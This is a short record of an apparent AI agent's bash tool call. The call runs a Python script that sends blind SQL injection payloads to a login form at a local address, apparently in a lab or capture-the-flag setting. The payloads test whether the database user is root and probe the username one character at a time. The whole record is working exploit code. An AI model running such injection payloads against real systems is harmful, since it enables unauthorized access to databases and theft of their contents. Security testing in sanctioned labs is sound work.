# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse\n\ndef q(payload):\n    data=urllib.parse.urlencode({'username':payload,'password':'xAAAAAAAA','submit':'submit'}).encode()\n    return 'password' in urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\n\n# 查询当前用户是否 root\nprint('root user:', q(\"admin' AND SUBSTRING(USER(),1,4)='root' AND '1'='1\"))\nprint('user starts a:', q(\"admin' AND ASCII(SUBSTRING(USER(),1,1))\u003e96 AND '1'='1\"))\nEOF","timeout":60},"identifier":"check_db_user"}
```

